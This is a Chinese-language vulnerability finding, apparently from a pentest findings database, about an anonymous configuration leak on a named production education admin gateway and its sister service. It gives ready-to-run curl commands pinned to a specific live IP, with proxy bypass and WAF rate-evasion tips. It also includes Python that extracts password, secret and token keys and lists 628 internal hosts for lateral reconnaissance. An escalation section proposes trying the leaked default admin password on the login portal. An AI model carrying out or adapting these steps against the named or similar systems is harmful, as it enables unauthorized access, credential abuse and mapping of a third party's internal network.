# 生产教育管理网关 /$gaea/js-conf 匿名泄露明文管理默认口令与全量环境配置

## 结论

生产环境（`env=product`）的 SDP 教育管理网关 `edu-admin-gateway.sdp.cn.ndhy.com`
（边缘 `180.184.143.133`，Spring + `com.nd.gaea` 栈）对**完全匿名、无 Cookie / Authorization**
的 `GET /$gaea/js-conf` 返回 200 / 1228B 的 `gaea_js_config`，其中：

- `manage.defaultPwd.isJapan` —— **明文管理端默认口令**（正文按凭据脱敏为 `<REDACTED>`，
  与 beta 预发布环境的值完全一致 ⇒ 厂商通用默认口令，不是本环境特有）；
- `manage.portal.web.url` —— 聚合管理后台地址；
- `edu-admin.api.url` / `edu-admin.service.url` / `cs.service.name` / `cs.service.url.https`
  / `uc.sdk.uri` —— 管理 API、管理服务、内容服务、UC 认证网关坐标；
- `env` = `product`。

同族生产管理服务 `edu-admin-service.sdp.cn.ndhy.com` 的同一路径匿名返回 **119620B 全量生产配置
（1617 个键 / 628 个不同内部主机）**，覆盖 vlab / test / debug / beta 等环境。

负控：`GET /zzq32094rand1` → 403 `{"code":"WAF/ACCESS_DENIED",...}`，说明 `/$gaea/js-conf`
的 200 是服务端**显式列为匿名可读**，不是通配放行兜底，泄露是真实配置回吐。

**关键情报：生产环境同样会吐 js-conf。** 既有条目的「打的是生产域名 → 生产通常不吐 js-conf，
别据此判不存在」这条失败原因在本例被推翻，生产实例同样存在该缺陷且直接带明文默认口令。

定级 **info-expose / medium**：已确证「明文管理默认口令 + 生产内部拓扑」可匿名读取，属可升级
凭据暴露；但**未实际登录验证**（UC 登录需两步 session + DES 协议，本轮只做到
`400 UC/INVALID_SESSION_ID` 即按请求预算停止），利用性属推断，勿当结论。

## 前置条件

- 出口能直连 `180.184.143.133:443`（普通公网即可）。
- 本机若有 mitm / 企业代理必须 `--noproxy '*'`，否则 CONNECT 隧道下常见 502 / 空包（假阴性）。
- 用 `--resolve <host>:443:<ip>` 把域名钉到 IP，SNI 保持为 Host。
  （DNS 解析出的边缘可能没有该 vhost，直接按 DNS 打会落到 `no Route matched` 而误判不存在。）
- 无需任何账号 / Cookie / Authorization；只发 GET、只读、间隔 ≥4s（前置 WAF 对频率敏感）。

## 复现

```bash
IP=180.184.143.133
H=edu-admin-gateway.sdp.cn.ndhy.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'

# 0) 判活：管理网关欢迎页
curl -sk --noproxy '*' -m 20 -A "$UA" --resolve "$H:443:$IP" \
  "https://$H/" -w '\n%{http_code} %{size_download}\n'
#   本例：200 / 161B  <title>Welcome Edu Admin</title>

# 1) 主判据：匿名读 gaea 运行时配置（$ 必须转义，或整段用单引号）
curl -sk --noproxy '*' -m 20 -A "$UA" --resolve "$H:443:$IP" \
  "https://$H/\$gaea/js-conf" -o gw.js -w '%{http_code} %{size_download}\n'
#   本例：200 / 1228B
#   var gaea_js_config = {
#     "edu-admin.api.url":"https://edu-admin-api.<内网域>",
#     "cs.service.name":"admin_cs",
#     "manage.portal.web.url":"https://admin.<内网域>",
#     "edu-admin.service.url":"https://edu-admin-service.<内网域>",
#     "cs.service.url.https":"https://cs.<内网域>",
#     "manage.defaultPwd.isJapan":"<REDACTED>",
#     "uc.sdk.uri":"https://uc-gateway.<内网域>/", ... };

# 2) 解析并挑出凭据类键
python3 - <<'PY'
import json,re
s=open('gw.js',encoding='utf-8',errors='ignore').read()
d=json.loads(re.search(r'\{.*\}',s,re.S).group(0))
print('keys',len(d),'env',d.get('env'))
for k,v in d.items():
    if re.search(r'pwd|passw|secret|token|key|cred',k,re.I):
        print(k,'=',v)
PY
#   本例：env=product，命中 manage.defaultPwd.<region>（明文；报告里按凭据处理，不写原值）

# 3) 负控：随机路径必须不是 200，用来排除「通配 200」
curl -sk --noproxy '*' -m 20 -A "$UA" --resolve "$H:443:$IP" \
  "https://$H/zzq32094rand1" -w '\n%{http_code} %{size_download}\n'
#   本例：403，{"code":"WAF/ACCESS_DENIED","message":"Permission denied. Please contact the administrator."}
#   ⇒ /$gaea/js-conf 的 200 是显式匿名放行

# 4) 横向：同族生产管理服务的同一端点（大配置）
curl -sk --noproxy '*' -m 20 -A "$UA" --resolve edu-admin-service.sdp.cn.ndhy.com:443:$IP \
  "https://edu-admin-service.sdp.cn.ndhy.com/\$gaea/js-conf" -o svc.js -w '%{http_code} %{size_download}\n'
#   本例：200 / 119620B，body 以 var gaea_js_config = { 开头

python3 - <<'PY'
import json,re,urllib.parse
d=json.loads(re.search(r'\{.*\}',open('svc.js',encoding='utf-8',errors='ignore').read(),re.S).group(0))
hosts={urllib.parse.urlparse(v).hostname for v in d.values() if isinstance(v,str)}
hosts.discard(None)
print('keys',len(d),'hosts',len(hosts))   # 本例 1617 键 / 628 个内部主机
print('\n'.join(sorted(hosts))[:2000])
PY
#   大配置里还能看到 vlab / test / debug / beta 等非生产环境的坐标 —— 横向侦察输入

# 5) 界定危害上限（可选）：UC 登录是两步协议，只做存在性判定，不喷洒
#    GET /v1.1/time 之类可得 200；直接打登录流程会回 400 UC/INVALID_SESSION_ID
#    ⇒ 本类环境需先取 session 再做 DES 加密报文，单次 GET 无法完成登录
```

## 判据

1. `GET /$gaea/js-conf` 零凭据返回 200，body 以 `var gaea_js_config = {` 开头且可被 JSON 解析；
2. 解析结果中存在 `manage.defaultPwd.*`（或 `*password*` / `*secret*`）**且值为明文**
   ⇒ 从「拓扑泄露」升级为「凭据暴露」；
3. 随机路径返回 403/404 而非 200 ⇒ 排除通配放行，确认该端点是服务端显式匿名可读；
4. 同族 ≥2 台主机（gateway 小配置 + service 大配置）在同一端点命中 ⇒ 配置系统级缺陷，非单机个例。

## 常见失败原因

1. 走了平台 / 企业 CONNECT 代理 → 502 / 0 字节，假阴性；用 `--noproxy '*'` 且换可直连出口。
2. 忘记 `--resolve` 或改了 SNI → 落到默认站点 / 边缘默认路由（`no Route matched`），
   误判「主机不存在」；应换同集群已知可用边缘 IP 重试。
3. `$gaea` 的 `$` 未转义被 shell 吃掉 → 请求退化成 `//gaea/js-conf` 或空路径。
4. 请求过密 → 前置 WAF 返 403/410 并丢弃 Host；降到 ≥4s、只用 GET。
5. 只打了根路径 `/` 就下结论 → 根路径是正常的欢迎页（161B），缺陷在 `/$gaea/js-conf`。
6. 以为「生产不吐 js-conf」而跳过生产实例 → 反例即本条，生产同样吐且带明文默认口令。

## 危害边界与升级方向

- 已达成：匿名读取**明文管理默认口令** + 聚合管理后台 / 管理 API / 管理服务 / 内容服务 /
  UC 网关坐标 + 628 个内部主机清单（涵盖 test/debug/beta 环境）—— info-expose / medium。
- **未达成**：未实际登录（UC 两步 session + DES，只到 `400 UC/INVALID_SESSION_ID`），
  未取得后台、未命令执行、未读写数据库。
- 升级方向（推断，需另行授权）：拿 `manage.portal.web.url` + `manage.defaultPwd.*` 对管理前端
  登录接口做 **1~2 次**单点验证（禁止字典喷洒，避免锁定与噪声）；再用 `edu-admin.api.url` /
  `uc.sdk.uri` 测同一 SDP 数据面准入。拿到 session 后注意 UC 报文需 DES 加密，不能单纯重放。
- 证伪条件：若该路径需要任何认证，或响应中不再含 `manage.defaultPwd` 键，则本结论不成立。

## 与既有条目的关系

- id=724：`edu-admin-gateway.beta.101.com`（43.132.195.205）的**预发布**同型缺陷，
  明文键与行为一致；本条是**生产环境**（`env=product`、边缘 180.184.143.133、另一域名族），
  并以真实回显推翻了 id=724 中「生产通常不吐 js-conf」的失败判据，不重复，互为版本/环境对照。
- id=721：`*.beta.cn.ndhy.com` 主机族在 118.196.14.93 上的匿名回栈 + 119KB js-conf；
  本条是该域族的**生产侧**（`*.sdp.cn.ndhy.com`）管理网关/管理服务，泄露内容为凭据面
  （明文默认口令），不是纯拓扑面。
- id=714：单机栈泄露（low），与本条端点、泄露内容均不同。
